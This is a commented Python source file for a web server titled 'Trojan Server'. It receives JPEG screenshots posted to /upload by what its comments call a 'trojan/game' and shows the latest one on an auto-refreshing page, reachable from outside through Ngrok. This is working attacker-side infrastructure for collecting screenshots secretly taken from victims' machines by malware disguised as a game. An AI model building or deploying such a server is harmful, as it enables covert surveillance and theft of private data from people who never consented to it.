# =====================================================================
# These are the built-in Python libraries used to create 
# the web server and handle file uploads.
# =====================================================================
from http.server import BaseHTTPRequestHandler, HTTPServer
import os
import cgi

# =====================================================================
# Configuration settings.
# HOST_NAME '0.0.0.0' allows the server to accept connections from 
# outside (like from Ngrok). PORT is 8000. 
# =====================================================================
HOST_NAME = '0.0.0.0'
PORT_NUMBER = 8000
UPLOAD_DIR = 'uploads'

# We ensure that the upload directory exists so we have a place to save the images
if not os.path.exists(UPLOAD_DIR):
    os.makedirs(UPLOAD_DIR)

# =====================================================================
# This class handles all incoming web requests (GET and POST).
# =====================================================================
class MyHandler(BaseHTTPRequestHandler):
    
    # =================================================================
    # This handles what happens when someone VISITS the website.
    # =================================================================
    def do_GET(self):
        # Serve the main HTML page if they visit the root URL
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            
            # =========================================================
            # The HTML page. The <meta http-equiv="refresh" 
            # content="30"> tag is what forces the browser to automatically 
            # refresh the page every 30 seconds to show the new image.
            # =========================================================
            html = """
            <html>
            <head>
                <title>Trojan Server</title>
                <meta http-equiv="refresh" content="30">
                <style>
                    body { font-family: Arial; text-align: center; background-color: #222; color: white; }
                    img { max-width: 90%; border: 2px solid red; margin-top: 20px; }
                </style>
            </head>
            <body>
                <h1>Latest Screenshot</h1>
                <p>Page refreshes automatically every 30 seconds.</p>
                <img src="/latest_screenshot.jpg" alt="Waiting for screenshot...">
            </body>
            </html>
            """
            self.wfile.write(bytes(html, "utf8"))
            
        # Serve the actual image file to the webpage
        elif self.path == '/latest_screenshot.jpg':
            try:
                # Open the saved image and send it to the browser
                with open(os.path.join(UPLOAD_DIR, 'latest_screenshot.jpg'), 'rb') as f:
                    self.send_response(200)
                    self.send_header('Content-type', 'image/jpeg')
                    self.end_headers()
                    self.wfile.write(f.read())
            except FileNotFoundError:
                self.send_error(404, "File not found")

    # =================================================================
    # This handles the incoming POST requests from the 
    # trojan/game. This is where the image gets received and saved.
    # =================================================================
    def do_POST(self):
        # Handle the incoming image upload
        if self.path == '/upload':
            # Read the exact number of bytes sent by the client
            length = int(self.headers['content-length'])
            raw_data = self.rfile.read(length)

            # Find where the image data actually starts and ends
            # This looks for the standard JPEG header bytes and footer bytes
            start_bytes = raw_data.find(b'\xff\xd8') # JPEG start marker
            end_bytes = raw_data.find(b'\xff\xd9')   # JPEG end marker

            if start_bytes != -1 and end_bytes != -1:
                # Extract the raw JPEG data
                image_data = raw_data[start_bytes:end_bytes + 2]
                
                # Save the image to the uploads folder
                filepath = os.path.join(UPLOAD_DIR, 'latest_screenshot.jpg')
                with open(filepath, 'wb') as f:
                    f.write(image_data)
                
                print(f"[+] Received screenshot, saved to {filepath}")
                
                # Send success response back to the trojan
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"Upload successful")
            else:
                self.send_error(400, "Invalid Image Data")

# =====================================================================
# This is the main execution block. It starts the server 
# and keeps it running, listening for incoming connections.
# =====================================================================
if __name__ == '__main__':
    server_class = HTTPServer
    httpd = server_class((HOST_NAME, PORT_NUMBER), MyHandler)
    print(f"Server started on http://{HOST_NAME}:{PORT_NUMBER}")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    httpd.server_close()